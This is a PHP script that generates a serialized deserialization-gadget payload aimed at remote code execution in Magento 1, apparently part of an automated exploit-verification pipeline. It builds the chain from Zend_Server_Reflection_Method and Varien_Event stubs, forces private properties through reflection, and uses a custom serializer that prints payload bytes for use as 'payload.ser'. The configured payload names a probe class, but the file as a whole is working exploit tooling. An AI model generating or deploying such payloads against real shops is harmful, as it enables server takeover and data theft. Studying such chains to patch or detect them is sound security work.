<?php
/**
 * PHP deserialization-chain payload generator
 * project: magento1  chain: rce-2
 * chain: → exh/tests/rce-2.sh → exh/proof/rce-2.ok
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-2.php > payload.ser
 */

namespace {
#[\AllowDynamicProperties]
class Zend_Server_Reflection_Method {
    public $_class;
    public $_classReflection;
    public $_reflection;
    public $_argv;
    public $_config;
    public $_description;
    public $_namespace;
    public $_prototypes;
    public $_return;
    public $_returnDesc;
    public $_paramDesc;
    public $_sigParams;
    public $_sigParamsDepth;
}

#[\AllowDynamicProperties]
class Varien_Event {
    public $_observers;
    public $_data;
    public $_hasDataChanges;
    public $_origData;
    public $_idFieldName;
    public $_isDeleted;
    public $_oldFieldsMap;
    public $_syncFieldsMap;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Zend_Server_Reflection_Method'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00_class", "\x00*\x00_classReflection", "\x00*\x00_reflection", "\x00*\x00_argv", "\x00*\x00_config", "\x00*\x00_description", "\x00*\x00_namespace", "\x00*\x00_prototypes", "\x00Zend_Server_Reflection_Function_Abstract\x00_return", "\x00Zend_Server_Reflection_Function_Abstract\x00_returnDesc", "\x00Zend_Server_Reflection_Function_Abstract\x00_paramDesc", "\x00Zend_Server_Reflection_Function_Abstract\x00_sigParams", "\x00Zend_Server_Reflection_Function_Abstract\x00_sigParamsDepth"];
setp($v1, "_class", "Varien_RceProbe2");
setp($v1, "_classReflection", null);
$v4 = (new \ReflectionClass('Varien_Event'))->newInstanceWithoutConstructor();
$v4->__props = ["\x00*\x00_observers", "\x00*\x00_data", "\x00*\x00_hasDataChanges", "\x00*\x00_origData", "\x00*\x00_idFieldName", "\x00*\x00_isDeleted", "\x00*\x00_oldFieldsMap", "\x00*\x00_syncFieldsMap"];
setp($v4, "_observers", null);
setp($v4, "_data", ["name" => "probe"]);
setp($v4, "_hasDataChanges", false);
setp($v4, "_origData", null);
setp($v4, "_idFieldName", null);
setp($v4, "_isDeleted", false);
setp($v4, "_oldFieldsMap", []);
setp($v4, "_syncFieldsMap", []);
setp($v1, "_reflection", $v4);
setp($v1, "_argv", []);
setp($v1, "_config", []);
setp($v1, "_description", "");
setp($v1, "_namespace", "");
setp($v1, "_prototypes", []);
setp($v1, "_return", null);
setp($v1, "_returnDesc", null);
setp($v1, "_paramDesc", null);
setp($v1, "_sigParams", null);
setp($v1, "_sigParamsDepth", null);

echo hunt_ws($v1);
}
